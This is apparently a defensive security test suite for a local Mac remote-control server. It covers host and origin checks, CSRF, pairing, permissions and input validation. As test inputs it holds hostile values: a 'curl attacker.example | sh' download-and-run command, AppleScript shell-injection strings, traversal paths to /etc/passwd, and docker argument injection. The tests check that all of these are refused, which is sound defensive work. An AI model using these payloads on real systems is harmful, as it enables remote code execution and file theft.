// Security tests: runs a real server on a temporary data folder and attacks it over HTTP and WebSocket.
// Run with `npm test`. Build the web app first (`npm run build`) to include the static-file checks.
import { after, before, test } from 'node:test';
import assert from 'node:assert/strict';
import { spawn, type ChildProcess } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import { request } from 'node:http';
import { hostname, tmpdir } from 'node:os';
import { join } from 'node:path';
import WebSocket from 'ws';
import { hostnameOf, isPrivateAddress } from '../server/src/net.ts';

const PORT = 18000 + Math.floor(Math.random() * 2000);
const HOST = `localhost:${PORT}`;
// A non-loopback name the server accepts: requests using it are treated as a LAN device, not the host.
const LAN = `${hostname().toLowerCase().replace(/\.local$/, '')}.local:${PORT}`;
const dataDir = mkdtempSync(join(tmpdir(), 'kdeko-test-'));
let server: ChildProcess;

type Res = { status: number; headers: Record<string, string | string[] | undefined>; body: string; json: any };

function http(path: string, opts: { method?: string; host?: string; headers?: Record<string, string>; body?: unknown; raw?: string } = {}): Promise<Res> {
  const payload = opts.raw ?? (opts.body !== undefined ? JSON.stringify(opts.body) : undefined);
  const headers: Record<string, string> = { host: opts.host ?? HOST, ...opts.headers };
  if (payload !== undefined) headers['content-type'] ??= 'application/json';
  return new Promise((resolve, reject) => {
    const r = request({ host: '127.0.0.1', port: PORT, path, method: opts.method ?? (payload ? 'POST' : 'GET'), headers }, (res) => {
      let body = '';
      res.on('data', (d) => (body += d));
      res.on('end', () => {
        let json: any;
        try {
          json = JSON.parse(body);
        } catch {}
        resolve({ status: res.statusCode ?? 0, headers: res.headers, body, json });
      });
    });
    r.on('error', reject);
    if (payload !== undefined) r.write(payload);
    r.end();
  });
}

const api = (path: string, opts: Parameters<typeof http>[1] = {}) => http(path, { ...opts, headers: { 'x-kdeko': '1', ...opts.headers } });
const asDevice = (cookie: string, path: string, opts: Parameters<typeof http>[1] = {}) => api(path, { ...opts, host: LAN, headers: { cookie, ...opts.headers } });

function cookieOf(res: Res): string {
  const set = res.headers['set-cookie'];
  const first = Array.isArray(set) ? set[0] : set;
  assert.ok(first, 'expected a session cookie');
  return first.split(';')[0];
}

async function pairingCode(): Promise<string> {
  return (await api('/api/host/pairing')).json.code;
}

/** Opens a socket and resolves with how it ended or the first message. */
function socket(host: string, headers: Record<string, string> = {}) {
  const ws = new WebSocket(`ws://127.0.0.1:${PORT}/ws`, { headers: { host, origin: `http://${host}`, ...headers } });
  const closed = new Promise<{ code: number }>((resolve) => {
    ws.on('close', (code) => resolve({ code }));
    ws.on('unexpected-response', (_req, res) => resolve({ code: res.statusCode ?? 0 }));
    ws.on('error', () => {});
  });
  const opened = new Promise<boolean>((resolve) => {
    ws.on('open', () => resolve(true));
    ws.on('close', () => resolve(false));
    ws.on('unexpected-response', () => resolve(false));
  });
  const next = (pred: (m: any) => boolean) =>
    new Promise<any>((resolve) => ws.on('message', (d) => {
      const m = JSON.parse(String(d));
      if (pred(m)) resolve(m);
    }));
  return { ws, closed, opened, next };
}

let deviceCookie = '';

before(async () => {
  server = spawn(process.execPath, ['--import', 'tsx', 'server/src/index.ts'], {
    // HOME points at the temp folder so storage cleaning can never touch real files.
    env: { ...process.env, HOME: dataDir, PORT: String(PORT), KDEKO_DATA: dataDir, KDEKO_SUPERVISED: '1', KDEKO_NOTIFY: '0', KDEKO_NATIVE_DRY_RUN: '1', KDEKO_WEB_DIR: join(process.cwd(), 'web', 'dist') },
    stdio: ['pipe', 'pipe', 'inherit'],
  });
  await new Promise<void>((resolve, reject) => {
    const t = setTimeout(() => reject(new Error('server did not start')), 20_000);
    server.stdout!.on('data', (d) => {
      const m = String(d).match(/KDEKO_READY (.*)/);
      if (!m) return;
      clearTimeout(t);
      assert.equal(JSON.parse(m[1]).port, PORT, 'test port was taken; rerun');
      resolve();
    });
  });
});

after(() => {
  server?.kill();
  rmSync(dataDir, { recursive: true, force: true });
});

// ---------- network layer ----------

test('only private and loopback addresses are classed as local', () => {
  for (const ip of ['127.0.0.1', '::1', '::ffff:192.168.1.5', '10.0.0.8', '172.20.1.1', '169.254.3.3', 'fd12:3456::1', 'fe80::1']) assert.ok(isPrivateAddress(ip), ip);
  for (const ip of ['8.8.8.8', '172.32.0.1', '100.64.0.1', '2001:4860::8888', '::ffff:1.1.1.1', '', undefined]) assert.ok(!isPrivateAddress(ip), String(ip));
  assert.equal(hostnameOf('Example.COM:8080'), 'example.com');
  assert.equal(hostnameOf('[::1]:8080'), '[::1]');
});

test('security headers are sent', async () => {
  const r = await http('/');
  assert.match(String(r.headers['content-security-policy']), /frame-ancestors 'none'/);
  assert.match(String(r.headers['content-security-policy']), /default-src 'self'/);
  assert.equal(r.headers['x-frame-options'], 'DENY');
  assert.equal(r.headers['x-content-type-options'], 'nosniff');
  assert.equal(r.headers['referrer-policy'], 'no-referrer');
});

test('unknown Host headers are refused (DNS rebinding)', async () => {
  assert.equal((await http('/api/session', { host: 'attacker.example' })).status, 421);
  assert.equal((await http('/api/session', { host: `attacker.example:${PORT}` })).status, 421);
  assert.equal((await socket('attacker.example').closed).code, 421);
});

test('cross-origin requests and sockets are refused', async () => {
  assert.equal((await http('/api/session', { headers: { origin: 'http://attacker.example' } })).status, 403);
  assert.equal((await http('/api/session', { headers: { origin: 'null' } })).status, 403);
  assert.equal((await socket(HOST, { origin: 'http://attacker.example' }).closed).code, 403);
});

test('state-changing requests need the X-KDEKO header (CSRF)', async () => {
  const r = await http('/api/host/pairing/rotate', { body: {} });
  assert.equal(r.status, 403);
  const form = await http('/api/pair', { raw: 'code=123456&name=x', headers: { 'content-type': 'application/x-www-form-urlencoded' } });
  assert.equal(form.status, 403);
});

test('static files cannot escape the web folder', async () => {
  for (const p of ['/..%2f..%2fpackage.json', '/%2e%2e/%2e%2e/package.json', '/../../etc/passwd', '/assets/..%2f..%2f..%2fserver%2fsrc%2fauth.ts']) {
    const r = await http(p);
    assert.ok(!r.body.includes('"name": "kdeko"') && !r.body.includes('root:') && !r.body.includes('timingSafeEqual'), `leak via ${p}`);
  }
});

// ---------- authentication ----------

test('LAN clients without a session get nothing', async () => {
  assert.deepEqual((await http('/api/session', { host: LAN })).json, { role: null });
  assert.equal((await http('/api/profiles', { host: LAN })).status, 401);
  assert.equal((await http('/api/profiles', { host: LAN, headers: { cookie: 'kdeko_session=forgedforgedforgedforgedforged' } })).status, 401);
  assert.equal((await socket(LAN).closed).code, 4401);
});

test('app icons and artwork need a session and only resolve installed apps', async () => {
  assert.equal((await http('/api/apps', { host: LAN })).status, 401);
  assert.equal((await http('/api/apps/icon/Music', { host: LAN })).status, 401);
  assert.equal((await http('/api/nowplaying/artwork', { host: LAN })).status, 401);
  for (const name of ['..%2F..%2F..%2Fetc%2Fpasswd', '%2FSystem%2FApplications%2FMusic.app', 'No%20Such%20App%20Here']) {
    assert.equal((await http(`/api/apps/icon/${name}`)).status, 404, name);
  }
  assert.ok(Array.isArray((await http('/api/apps')).json));
});

test('pairing issues an HttpOnly SameSite=Strict cookie and the code is single use', async () => {
  const code = await pairingCode();
  const r = await api('/api/pair', { host: LAN, body: { code, name: 'Test phone' } });
  assert.equal(r.status, 200);
  const raw = String(r.headers['set-cookie']);
  assert.match(raw, /HttpOnly/);
  assert.match(raw, /SameSite=Strict/);
  deviceCookie = cookieOf(r);
  assert.equal((await asDevice(deviceCookie, '/api/session')).json.role, 'device');

  const reuse = await api('/api/pair', { host: LAN, body: { code, name: 'Second' } });
  assert.equal(reuse.status, 403, 'a used code must not pair again');
});

test('approval requests need the host and only the requester can claim', async () => {
  const req = await api('/api/pair/request', { host: LAN, body: { name: 'Tablet' } });
  assert.equal(req.status, 200);
  const { secret } = req.json;
  assert.equal((await api('/api/pair/claim', { host: LAN, body: { secret } })).json.status, 'pending');
  assert.equal((await api('/api/pair/claim', { host: LAN, body: { secret: 'x'.repeat(32) } })).json.status, 'expired');
  // A device cannot approve requests; only the host can.
  const pending = (await api('/api/host/pairing')).json.requests[0];
  assert.equal((await asDevice(deviceCookie, `/api/host/pairing/requests/${pending.id}`, { body: { approve: true } })).status, 403);
  assert.equal((await api(`/api/host/pairing/requests/${pending.id}`, { body: { approve: false } })).status, 200);
  assert.equal((await api('/api/pair/claim', { host: LAN, body: { secret } })).json.status, 'denied');
});

// ---------- authorization ----------

test('devices cannot use host-only endpoints', async () => {
  for (const [method, path, body] of [
    ['GET', '/api/host/devices'],
    ['GET', '/api/host/logs'],
    ['GET', '/api/host/pairing'],
    ['PUT', '/api/host/settings', { port: 9999 }],
    ['POST', '/api/host/pairing/rotate', {}],
    ['POST', '/api/docker/containers/web', { op: 'stop' }],
  ] as const) {
    const r = await asDevice(deviceCookie, path, { method, body });
    assert.equal(r.status, 403, `${method} ${path}`);
  }
});

test('only open Dock apps can be switched or quit, and force quit needs confirmation', async () => {
  assert.equal((await api('/api/open-apps/1', { body: { op: 'forcequit' } })).status, 400, 'force quit without confirm');
  assert.equal((await api('/api/open-apps/abc', { body: { op: 'quit' } })).status, 400);
  assert.equal((await api(`/api/open-apps/${process.pid}`, { body: { op: 'kill' } })).status, 400);
  // launchd and this test process aren't Dock apps; 503 when the native helper can't be built.
  for (const pid of [1, process.pid]) assert.ok([404, 503].includes((await api(`/api/open-apps/${pid}`, { body: { op: 'quit' } })).status), `pid ${pid}`);
  assert.equal((await http('/api/open-apps', { host: LAN })).status, 401);
});

test('storage cleaning is limited to safe locations, needs confirmation, and the Trash is Mac-only', async () => {
  const caches = join(dataDir, 'Library', 'Caches');
  mkdirSync(join(caches, 'com.example.app'), { recursive: true });
  writeFileSync(join(caches, 'com.example.app', 'blob.bin'), 'x'.repeat(4096));
  mkdirSync(join(dataDir, 'Downloads'), { recursive: true });
  writeFileSync(join(dataDir, 'Downloads', 'keep.txt'), 'keep');

  assert.equal((await asDevice(deviceCookie, '/api/storage/trash/clean', { body: { confirm: true } })).status, 403, 'device emptying Trash');
  assert.equal((await asDevice(deviceCookie, '/api/storage/caches/clean', { body: {} })).status, 400, 'no confirmation');
  assert.equal((await asDevice(deviceCookie, '/api/storage/downloads/clean', { body: { confirm: true } })).status, 400, 'downloads is review-only');
  assert.equal((await asDevice(deviceCookie, '/api/storage/..%2F..%2Fetc/clean', { body: { confirm: true } })).status, 404);
  assert.equal((await http('/api/storage', { host: LAN })).status, 401);

  const r = await asDevice(deviceCookie, '/api/storage/caches/clean', { body: { confirm: true } });
  assert.equal(r.status, 200);
  assert.deepEqual(readdirSync(caches), [], 'cache contents removed');
  assert.ok(existsSync(caches), 'the folder itself is kept');
  assert.ok(existsSync(join(dataDir, 'Downloads', 'keep.txt')), 'other folders untouched');
});

const profileWith = (action: unknown, confirm = false) => ({
  id: 'sec-test',
  name: 'Security test',
  columns: 4,
  pages: [{ id: 'p1', name: 'Main', buttons: [{ id: 'b1', label: 'X', icon: 'Square', color: 'default', size: 1, confirm, action }] }],
});

test('devices can only press buttons until the host allows editing', async () => {
  const body = profileWith({ type: 'keys', combo: 'cmd+space' });
  assert.equal((await asDevice(deviceCookie, '/api/profiles/sec-test', { method: 'PUT', body })).status, 403);
  assert.equal((await asDevice(deviceCookie, '/api/profiles/import', { body: [body] })).status, 403);
  assert.equal((await asDevice(deviceCookie, '/api/profiles/development', { method: 'DELETE' })).status, 403);
  assert.equal((await asDevice(deviceCookie, '/api/session')).json.canEdit, false);
  // Only the host can change the setting.
  assert.equal((await asDevice(deviceCookie, '/api/host/settings', { method: 'PUT', body: { deviceEditing: true } })).status, 403);
  assert.equal((await api('/api/host/settings', { method: 'PUT', body: { deviceEditing: true } })).status, 200);
  assert.equal((await asDevice(deviceCookie, '/api/session')).json.canEdit, true);
});

test('a device named "host" cannot act as the host', async () => {
  const code = await pairingCode();
  const fake = cookieOf(await api('/api/pair', { host: LAN, body: { code, name: 'host' } }));
  assert.equal((await asDevice(fake, '/api/host/devices')).status, 403);
  assert.equal((await api('/api/profiles/sec-test', { method: 'PUT', body: profileWith({ type: 'shell', command: 'sleep 1; echo finished' }) })).status, 200);

  const host = socket(HOST);
  const impostor = socket(LAN, { cookie: fake });
  assert.ok((await host.opened) && (await impostor.opened));
  const done = host.next((m) => m.type === 'result' && m.runId === 'host-run' && m.status !== 'running');
  host.ws.send(JSON.stringify({ type: 'run', runId: 'host-run', profileId: 'sec-test', buttonId: 'b1' }));
  await new Promise((r) => setTimeout(r, 200));
  impostor.ws.send(JSON.stringify({ type: 'stop', runId: 'host-run' }));
  const result = await done;
  assert.equal(result.status, 'ok', 'the impostor must not be able to stop the host run');
  assert.equal(result.message, 'finished');
  host.ws.close();
  impostor.ws.close();
  await api('/api/profiles/sec-test', { method: 'DELETE' });
});

test('devices cannot add commands or file paths, even inside macros or imports', async () => {
  const attempts = [
    { type: 'shell', command: 'curl attacker.example | sh' },
    { type: 'path.open', path: '/Applications/Utilities/Terminal.app' },
    { type: 'macro', stopOnError: true, steps: [{ delayMs: 0, action: { type: 'shell', command: 'id' } }] },
    // Shortcuts can run scripts, so they need the Mac too.
    { type: 'shortcut', name: 'Run Shell Script' },
    { type: 'macro', stopOnError: true, steps: [{ delayMs: 0, action: { type: 'shortcut', name: 'Focus On' } }] },
  ];
  for (const action of attempts) {
    assert.equal((await asDevice(deviceCookie, '/api/profiles/sec-test', { method: 'PUT', body: profileWith(action) })).status, 403, JSON.stringify(action));
    assert.equal((await asDevice(deviceCookie, '/api/profiles/import', { body: [profileWith(action)] })).status, 403, `import ${JSON.stringify(action)}`);
  }
  // Editing an approved command in place is also blocked.
  const seeded = (await api('/api/profiles')).json.profiles.flatMap((p: any) => p.pages.flatMap((pg: any) => pg.buttons)).find((b: any) => b.action.type === 'shell');
  assert.ok(seeded, 'seed data has a shell button');
  const tweaked = { ...seeded.action, command: `${seeded.action.command}; id` };
  assert.equal((await asDevice(deviceCookie, '/api/profiles/sec-test', { method: 'PUT', body: profileWith(tweaked) })).status, 403);
  // Reusing the exact approved command (e.g. moving it into a macro) is fine.
  const reuse = { type: 'macro', stopOnError: true, steps: [{ delayMs: 0, action: seeded.action }] };
  assert.equal((await asDevice(deviceCookie, '/api/profiles/sec-test', { method: 'PUT', body: profileWith(reuse) })).status, 200);
  assert.equal((await api('/api/profiles/sec-test', { method: 'DELETE' })).status, 200);
});

test('input validation rejects injection-shaped values', async () => {
  const bad = [
    { type: 'docker', op: 'stop', container: '--all' },
    { type: 'docker', op: 'stop', container: 'a b' },
    { type: 'url.open', url: 'javascript:alert(1)' },
    { type: 'url.open', url: 'file:///etc/passwd' },
    { type: 'nope' },
    { type: 'macro', stopOnError: true, steps: [{ delayMs: 0, action: { type: 'macro', stopOnError: true, steps: [] } }] },
  ];
  for (const action of bad) assert.equal((await api('/api/profiles/sec-test', { method: 'PUT', body: profileWith(action) })).status, 400, JSON.stringify(action));
  assert.equal((await api('/api/profiles/..%2f..%2fx', { method: 'PUT', body: profileWith({ type: 'none' }) })).status, 400);
  assert.equal((await api('/api/host/settings', { method: 'PUT', body: { port: 80 } })).status, 400);
  assert.equal((await api('/api/docker/containers/-rm', { body: { op: 'stop' } })).status, 400);
});

test('oversized bodies are refused', async () => {
  // The server answers 413 and closes the connection while the upload is still being sent, so the client may
  // see the reset before the response. Either way the body was refused.
  try {
    const r = await api('/api/profiles/import', { raw: JSON.stringify({ junk: 'x'.repeat(2 * 1024 * 1024) }) });
    assert.equal(r.status, 413);
  } catch (e) {
    assert.ok(['EPIPE', 'ECONNRESET'].includes((e as NodeJS.ErrnoException).code ?? ''), String(e));
  }
});

test('buttons marked "ask before running" need explicit confirmation', async () => {
  assert.equal((await api('/api/profiles/sec-test', { method: 'PUT', body: profileWith({ type: 'shell', command: 'echo confirmed' }, true) })).status, 200);
  const s = socket(LAN, { cookie: deviceCookie });
  assert.ok(await s.opened);
  const first = s.next((m) => m.type === 'result' && m.runId === 'r1');
  s.ws.send(JSON.stringify({ type: 'run', runId: 'r1', profileId: 'sec-test', buttonId: 'b1' }));
  assert.equal((await first).message, 'Confirmation required');
  const second = s.next((m) => m.type === 'result' && m.runId === 'r2' && m.status !== 'running');
  s.ws.send(JSON.stringify({ type: 'run', runId: 'r2', profileId: 'sec-test', buttonId: 'b1', confirmed: true }));
  assert.equal((await second).message, 'confirmed');
  // Clients name buttons; they can never send an action to run.
  const injected = s.next((m) => m.type === 'result' && m.runId === 'r3');
  s.ws.send(JSON.stringify({ type: 'run', runId: 'r3', profileId: 'sec-test', buttonId: 'nope', action: { type: 'shell', command: 'id' } }));
  assert.equal((await injected).message, 'Button no longer exists');
  s.ws.close();
  await api('/api/profiles/sec-test', { method: 'DELETE' });
});

test('playlists: ids and Spotify links are validated before reaching AppleScript', async () => {
  const { spotifyUri } = await import('../server/src/music.ts');
  assert.equal(spotifyUri('https://open.spotify.com/playlist/37i9dQZF1DXcBWIGoYBM5M?si=abc'), 'spotify:playlist:37i9dQZF1DXcBWIGoYBM5M');
  assert.equal(spotifyUri('https://open.spotify.com/intl-de/album/4aawyAB9vmqN3uQ7FjRGTy'), 'spotify:album:4aawyAB9vmqN3uQ7FjRGTy');
  assert.equal(spotifyUri('spotify:playlist:37i9dQZF1DXcBWIGoYBM5M'), 'spotify:playlist:37i9dQZF1DXcBWIGoYBM5M');
  for (const bad of ['spotify:playlist:abc" & do shell script "id', 'https://evil.example/playlist/37i9dQZF1DXcBWIGoYBM5M', 'spotify:track:37i9dQZF1DXcBWIGoYBM5M', 'javascript:alert(1)']) {
    assert.equal(spotifyUri(bad), null, bad);
  }

  // Unpaired clients get nothing.
  assert.equal((await api('/api/music/Music/playlists', { host: LAN })).status, 401);
  assert.equal((await api('/api/music/play', { host: LAN, body: { app: 'Music', playlist: '0123456789ABCDEF', shuffle: false } })).status, 401);

  // Malformed ids never get as far as AppleScript.
  const badIds = ['"); do shell script "id', '0123', 'ZZZZZZZZZZZZZZZZ', '0123456789ABCDEF0'];
  for (const id of badIds) {
    assert.equal((await asDevice(deviceCookie, '/api/music/play', { body: { app: 'Music', playlist: id, shuffle: true } })).status, 400, id);
  }
  assert.equal((await asDevice(deviceCookie, '/api/music/Music/playlists/' + encodeURIComponent('x" & quit') + '/tracks')).status, 400);
  assert.equal((await asDevice(deviceCookie, '/api/music/play', { body: { app: 'Music', playlist: '0123456789ABCDEF', shuffle: false, track: 0 } })).status, 400);
  assert.equal((await asDevice(deviceCookie, '/api/music/play', { body: { app: 'Winamp', playlist: 'x', shuffle: false } })).status, 400);

  // Spotify links: saved normalized, bad ones refused, duplicates merged, removable.
  assert.equal((await asDevice(deviceCookie, '/api/music/Spotify/playlists', { body: { link: 'https://evil.example/x', name: 'x' } })).status, 400);
  const saved = await asDevice(deviceCookie, '/api/music/Spotify/playlists', { body: { link: 'https://open.spotify.com/playlist/37i9dQZF1DXcBWIGoYBM5M?si=1', name: 'Focus' } });
  assert.equal(saved.status, 200);
  assert.equal(saved.json.uri, 'spotify:playlist:37i9dQZF1DXcBWIGoYBM5M');
  const again = await asDevice(deviceCookie, '/api/music/Spotify/playlists', { body: { link: 'spotify:playlist:37i9dQZF1DXcBWIGoYBM5M', name: 'Dup' } });
  assert.equal(again.json.id, saved.json.id);
  assert.equal((await asDevice(deviceCookie, '/api/music/Spotify/playlists')).json.playlists.length, 1);
  assert.equal((await asDevice(deviceCookie, '/api/music/play', { body: { app: 'Spotify', playlist: 'unknown', shuffle: false } })).status, 502);
  assert.equal((await asDevice(deviceCookie, `/api/music/Spotify/playlists/${saved.json.id}`, { method: 'DELETE' })).status, 200);
  assert.equal((await asDevice(deviceCookie, `/api/music/Spotify/playlists/${saved.json.id}`, { method: 'DELETE' })).status, 404);
});

test('Shortcuts: the host can add them, invalid ones are refused, and listing needs pairing', async () => {
  assert.equal((await api('/api/profiles/sec-test', { method: 'PUT', body: profileWith({ type: 'shortcut', name: 'Focus On' }) })).status, 200);
  assert.equal((await api('/api/profiles/sec-test', { method: 'PUT', body: profileWith({ type: 'shortcut', name: '' }) })).status, 400);
  assert.equal((await api('/api/profiles/sec-test', { method: 'PUT', body: profileWith({ type: 'shortcut', name: 'x'.repeat(201) }) })).status, 400);
  assert.equal((await api('/api/profiles/sec-test', { method: 'DELETE' })).status, 200);
  assert.equal((await api('/api/shortcuts', { host: LAN })).status, 401);
  const list = await asDevice(deviceCookie, '/api/shortcuts');
  assert.equal(list.status, 200);
  assert.ok(Array.isArray(list.json.names));
});

test('Accessibility: status comes from the Mac app, and only the Mac can ask for it', async () => {
  const out: string[] = [];
  const listen = (d: Buffer) => out.push(String(d));
  server.stdout!.on('data', listen);
  try {
    server.stdin!.write('KDEKO_ACCESSIBILITY 0\n');
    await new Promise((r) => setTimeout(r, 150));
    assert.equal((await api('/api/host/settings')).json.accessibility, false);
    assert.equal((await asDevice(deviceCookie, '/api/host/permissions/accessibility', { body: {} })).status, 403);
    assert.equal((await api('/api/host/permissions/accessibility', { body: {} })).status, 200);
    await new Promise((r) => setTimeout(r, 150));
    assert.ok(out.join('').includes('KDEKO_REQUEST_ACCESSIBILITY'), 'asks the Mac app to show the prompt');

    // Once allowed, nothing more is asked.
    out.length = 0;
    server.stdin!.write('KDEKO_ACCESSIBILITY 1\n');
    await new Promise((r) => setTimeout(r, 150));
    assert.equal((await api('/api/host/settings')).json.accessibility, true);
    await api('/api/host/permissions/accessibility', { body: {} });
    await new Promise((r) => setTimeout(r, 150));
    assert.ok(!out.join('').includes('KDEKO_REQUEST_ACCESSIBILITY'));
    server.stdin!.write('KDEKO_ACCESSIBILITY garbage\n');
    await new Promise((r) => setTimeout(r, 100));
    assert.equal((await api('/api/host/settings')).json.accessibility, true, 'malformed lines are ignored');
  } finally {
    server.stdout!.off('data', listen);
  }
});

test('music controls only accept typed values', async () => {
  const { ClientMessageSchema } = await import('../shared/schema.ts');
  const ok = (m: object) => ClientMessageSchema.safeParse({ type: 'player-set', app: 'Music', ...m }).success;
  assert.ok(ok({ seek: 42.5 }));
  assert.ok(ok({ volume: 0, shuffle: true, repeat: 'one' }));
  assert.ok(!ok({ volume: 101 }));
  assert.ok(!ok({ volume: 5.5 }));
  assert.ok(!ok({ seek: -1 }));
  assert.ok(!ok({ repeat: 'sometimes' }));
  assert.ok(!ok({ shuffle: 'true; do shell script "id"' }));
  assert.ok(!ClientMessageSchema.safeParse({ type: 'player-set', app: 'Winamp', volume: 5 }).success);
  // YouTube is a source too, and the switcher only takes known sources (or null for automatic).
  assert.ok(ok({ app: 'YouTube', seek: 10 }));
  assert.ok(ClientMessageSchema.safeParse({ type: 'player', app: 'YouTube', op: 'next' }).success);
  assert.ok(ClientMessageSchema.safeParse({ type: 'player-prefer', app: 'YouTube' }).success);
  assert.ok(ClientMessageSchema.safeParse({ type: 'player-prefer', app: null }).success);
  assert.ok(!ClientMessageSchema.safeParse({ type: 'player-prefer', app: 'Safari" & quit' }).success);
});

test('revoking a device ends its session and live socket', async () => {
  const s = socket(LAN, { cookie: deviceCookie });
  assert.ok(await s.opened);
  const devices = (await api('/api/host/devices')).json;
  const me = devices.find((d: any) => d.name === 'Test phone');
  assert.equal((await api(`/api/host/devices/${me.id}`, { method: 'DELETE' })).status, 200);
  assert.equal((await s.closed).code, 4401);
  assert.equal((await asDevice(deviceCookie, '/api/profiles')).status, 401);
});

// Runs last: it uses up this address's pairing attempts.
test('pairing codes cannot be brute-forced', async () => {
  const statuses: number[] = [];
  for (let i = 0; i < 6; i++) statuses.push((await api('/api/pair', { host: LAN, body: { code: String(100000 + i), name: 'guess' } })).status);
  assert.ok(statuses.includes(429), `expected rate limiting, got ${statuses.join(',')}`);
  assert.ok(statuses.every((s) => s === 403 || s === 429), statuses.join(','));
  // Even the right code is refused while rate limited.
  assert.equal((await api('/api/pair', { host: LAN, body: { code: await pairingCode(), name: 'guess' } })).status, 429);
});
